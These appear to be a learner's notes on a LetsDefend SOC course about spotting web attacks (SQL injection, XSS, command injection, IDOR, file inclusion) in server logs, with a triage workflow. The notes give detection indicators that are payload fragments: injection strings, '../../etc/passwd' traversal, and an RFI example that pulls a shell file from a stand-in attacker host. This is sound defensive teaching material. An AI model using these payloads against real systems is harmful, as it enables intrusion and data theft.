# Detecting Web Attacks

**Platform:** LetsDefend | **Path:** SOC Analyst | **Status:** Completed (9 lessons, 6 SOC alerts, 2 challenges)
**Goal:** Recognize common web attacks in logs and decide whether they succeeded.

---

## 1-2. Introduction and Why It Matters
Web applications are exposed to the whole Internet and often hold sensitive data, so they are a favorite target. SOC analysts usually see these attacks through **web server logs, WAF, proxy, and SIEM alerts**.

## 3. OWASP
**OWASP** is a non-profit that publishes the **OWASP Top 10**, a ranked list of the most critical web risks. The 2021 list: Broken Access Control, Cryptographic Failures, Injection, Insecure Design, Security Misconfiguration, Vulnerable and Outdated Components, Identification and Authentication Failures, Software and Data Integrity Failures, Security Logging and Monitoring Failures, SSRF. (The list gets updated, so check owasp.org for the latest.)

## 4. How Web Applications Work
- A browser (client) sends an **HTTP request**; the server returns an **HTTP response**.
- Request parts: **method** (GET, POST), **URL and parameters**, **headers** (User-Agent, Cookie), **body**.
- Common **status codes:** 200 OK, 301/302 redirect, 401 unauthorized, 403 forbidden, 404 not found, 500 server error.
- A typical log line shows: source IP, time, method, URL, status code, response size, and User-Agent.

**Why it matters:** Attack payloads hide in the URL, parameters, headers, or body. The **status code and response size** often show whether the attack worked.

## 5. SQL Injection (SQLi)
User input changes the database query itself.
- **Look for:** `'`, `--`, `OR 1=1`, `UNION SELECT`, `SLEEP(`, `information_schema`, often URL-encoded (`%27`, `%20`).
- **Types:** error/union-based (data returned directly), **blind** (true/false or time-based).
- **Success clues:** 500 errors that reveal database messages, unusual response sizes, or data in the response.
- **Fix:** parameterized queries.

## 6. Cross-Site Scripting (XSS)
Attacker JavaScript runs in a victim's browser. Types: **reflected**, **stored**, **DOM-based**.
- **Look for:** `<script>`, `onerror=`, `onload=`, `javascript:`, `alert(`, and encoded forms like `%3Cscript%3E`.
- **Fix:** output encoding, input validation, Content-Security-Policy.

## 7. Command Injection
User input reaches the server's operating system shell.
- **Look for:** separators `;`, `|`, `&&`, backticks, `$( )` followed by commands such as `whoami`, `ls`, `cat /etc/passwd`, `ping`, `curl`, `wget`.
- **Impact:** often full control of the server, so it is high priority.

## 8. IDOR (Insecure Direct Object Reference)
The attacker changes an identifier (like `id=101` to `id=102`) to access someone else's data because the server doesn't check ownership.
- **Look for:** one source quickly requesting many sequential IDs, or accessing resources that don't belong to its account.
- **Fix:** server-side authorization checks on every request.

## 9. RFI and LFI (Remote / Local File Inclusion)
- **LFI:** the app includes a file from the server. Look for **path traversal** such as `../../etc/passwd`, `..%2f`, or `C:\Windows\win.ini`.
- **RFI:** the app includes a file from an attacker's server, for example `?page=http://evil.example/shell.txt`, which can lead to code execution.

---

## Quick triage workflow for a web alert
1. Identify the **payload** and which attack type it matches
2. Is the source IP **internal or external**? Check its reputation
3. Did it **succeed**? Check the response status, response size, and the app's behavior
4. Look at **other requests from the same IP** (scanning, repeated attempts)
5. Decide: attempted only, or successful (possible compromise, so escalate and contain)
6. **Document** the evidence and reasoning

---

## Course reflections

### Takeaways
- The payload tells me the **attack type**, but the **response** tells me whether it worked. An attempt is not a breach.
- Attackers URL-encode payloads, so I should decode `%27`, `%3C`, `%2e%2e%2f` before judging a log line.
- Different attacks leave different fingerprints: quotes and `UNION` for SQLi, `<script>` for XSS, shell separators for command injection, `../` for LFI, and sequential IDs for IDOR.
- Command injection and successful RFI are the most serious, because they can give the attacker control of the server.
- One request is rarely the whole story. Checking other requests from the same IP shows scanning and persistence.

### Practice alerts
- 120 - SOC170 - Passwd Found in Requested URL - Possible LFI Attack
- 119 - SOC169 - Possible IDOR Attack Detected
- 116 - SOC166 - Javascript Code Detected in Requested URL
- 115 - SOC165 - Possible SQL Injection Payload Detected
- 118 - SOC168 - Whoami Command Detected in Request Body
- 117 - SOC167 - LS Command Detected in Requested URL

### Challenges
- HTTP Basic Auth
- Investigate Web Attack (log analysis of an `access.log` file)

_Solutions are intentionally not posted, per platform rules._

## Related notes
- [How to Investigate a SIEM Alert](../04-how-to-investigate-a-siem-alert/README.md)
- [Network Fundamentals](../../career-switch-path/01-network-fundamentals/README.md)
